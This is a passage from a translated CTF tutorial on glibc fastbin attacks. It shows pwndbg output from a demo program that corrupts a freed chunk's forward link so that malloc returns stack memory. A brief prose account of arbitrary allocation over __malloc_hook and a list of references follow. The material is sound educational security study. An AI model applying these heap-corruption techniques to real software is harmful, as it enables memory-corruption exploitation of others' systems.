In file: /home/ctf/CTF-Workspace/fastbin-attack/Alloc_to_Stack/example1.c
   27
   28     // The forward link now refers to the stack object.
   29     *(long long *)chunk1 = (long long)&stack_chunk;
   30
   31     // The first allocation returns the original chunk1.
 ► 32     malloc(0x10);
   33
   34     // The second allocation returns data in stack_chunk.
   35     chunk_a = malloc(0x10);
   36
   37     // Print the results.
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
01:0008│     0x7fff8cde1888 —▸ 0x40074d (__libc_csu_init+77) ◂— add rbx, 1
02:0010│ rdx 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
03:0018│     0x7fff8cde1898 ◂— 0x21 /* '!' */
04:0020│     0x7fff8cde18a0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
05:0028│     0x7fff8cde18a8 —▸ 0x400530 (_start) ◂— xor ebp, ebp
06:0030│     0x7fff8cde18b0 —▸ 0x7fff8cde19a0 ◂— 0x1
07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x40066a main+68
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> n
35          chunk_a = malloc(0x10);
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
 RAX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RBX  0x0
*RCX  0x7440b23deb20 (main_arena) ◂— 0x0
*RDX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RDI  0x0
*RSI  0x7440b23deb20 (main_arena) ◂— 0x0
*R8   0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 R9   0x0
 R10  0x8b8
 R11  0x7440b209e540 (free) ◂— push r13
 R12  0x400530 (_start) ◂— xor ebp, ebp
 R13  0x7fff8cde19a0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fff8cde18c0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
 RSP  0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RIP  0x400674 (main+78) ◂— mov edi, 0x10
 EFLAGS 0x202 [ cf pf af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x40065f <main+57>    lea    rdx, [rbp - 0x30]
   0x400663 <main+61>    mov    rax, qword ptr [rbp - 0x40]
   0x400667 <main+65>    mov    qword ptr [rax], rdx
   0x40066a <main+68>    mov    edi, 0x10
   0x40066f <main+73>    call   malloc@plt                      <malloc@plt>

 ► 0x400674 <main+78>    mov    edi, 0x10
   0x400679 <main+83>    call   malloc@plt                      <malloc@plt>

   0x40067e <main+88>    mov    qword ptr [rbp - 0x38], rax
   0x400682 <main+92>    mov    rax, qword ptr [rbp - 0x38]
   0x400686 <main+96>    mov    rsi, rax
   0x400689 <main+99>    mov    edi, 0x400788
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
In file: /home/ctf/CTF-Workspace/fastbin-attack/Alloc_to_Stack/example1.c
   30
   31     // The first allocation returns the original chunk1.
   32     malloc(0x10);
   33
   34     // The second allocation returns data in stack_chunk.
 ► 35     chunk_a = malloc(0x10);
   36
   37     // Print the results.
   38     printf("Address returned in chunk_a: %p\n", chunk_a);
   39     printf("Address of stack_chunk: %p\n", &stack_chunk);
   40     printf("Allocation on the stack: %s\n",
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
01:0008│     0x7fff8cde1888 —▸ 0x40074d (__libc_csu_init+77) ◂— add rbx, 1
02:0010│ r8  0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
03:0018│     0x7fff8cde1898 ◂— 0x21 /* '!' */
04:0020│     0x7fff8cde18a0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
05:0028│     0x7fff8cde18a8 —▸ 0x400530 (_start) ◂— xor ebp, ebp
06:0030│     0x7fff8cde18b0 —▸ 0x7fff8cde19a0 ◂— 0x1
07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x400674 main+78
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/8gx 0x20503000
0x20503000:     0x0000000000000000      0x0000000000000021 ← chunk header (prev_size, size)
0x20503010:     0x00007fff8cde1890      0x0000000000000000  ← fd points to stack_chunk
0x20503020:     0x0000000000000000      0x0000000000020fe1
0x20503030:     0x0000000000000000      0x0000000000000000
pwndbg> x/8gx 0x00007fff8cde1890
0x7fff8cde1890: 0x00007fff8cde18be      0x0000000000000021
0x7fff8cde18a0: 0x0000000000400700      0x0000000000400530
0x7fff8cde18b0: 0x00007fff8cde19a0      0x355e8484b10ddc00
0x7fff8cde18c0: 0x0000000000400700      0x00007440b203a840
pwndbg> p stack_chunk
$1 = {
  pre_size = 140735556753598,
  size = 33,
  fd = 4196096,
  bk = 4195632
}
pwndbg> p &stack_chunk
$2 = (CHUNK *) 0x7fff8cde1890
pwndbg>
```
The forward link in `chunk1` now points to the simulated `stack_chunk` on the stack.

### Takeaway
A fastbin allocation on the stack can overlap sensitive data such as a saved return address. The example depends on both a corrupted forward link and a plausible size field on the stack.

## Arbitrary allocation
Arbitrary allocation generalizes the preceding example to other writable regions, including the BSS, heap, and data segment. The allocator must see a valid size field at the destination, whether the value already exists or was placed there.

### A brief example

In the original trace, the first allocation reused `chunk1`. The next pointed into a region containing `__malloc_hook`. That overlap meant ordinary writes to the returned buffer could change a function hook in the version of glibc used here.

> **Editorial note.** The address-specific hook manipulation code and debugger walkthrough are omitted from this translation.

## References

- CTF-Wiki
    - [Fastbin Attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/fastbin-attack/)

- Blogs
    - [HAPPYers – Notes on free](https://www.e-com-net.com/article/1706111896937115648.htm)
    - [weixin_44304686 – Reading __libc_free in malloc.c](https://www.e-com-net.com/article/1292670405001158656.htm)

- CSDN
    - [Fastbin Attacks in Plain English, Part 2 – House of Spirit](https://blog.csdn.net/qq_41202237/article/details/109284167)
    - [Fastbin Attacks in Plain English, Part 4 – Arbitrary Allocation](https://blog.csdn.net/qq_41202237/article/details/112320919)

- Xianzhi
    - [YOLO – House of Spirit on the Heap](https://xz.aliyun.com/news/14155)

- Zhihu
    - [Binary Security and Heap Overflows – House of Spirit](https://zhuanlan.zhihu.com/p/78304033)
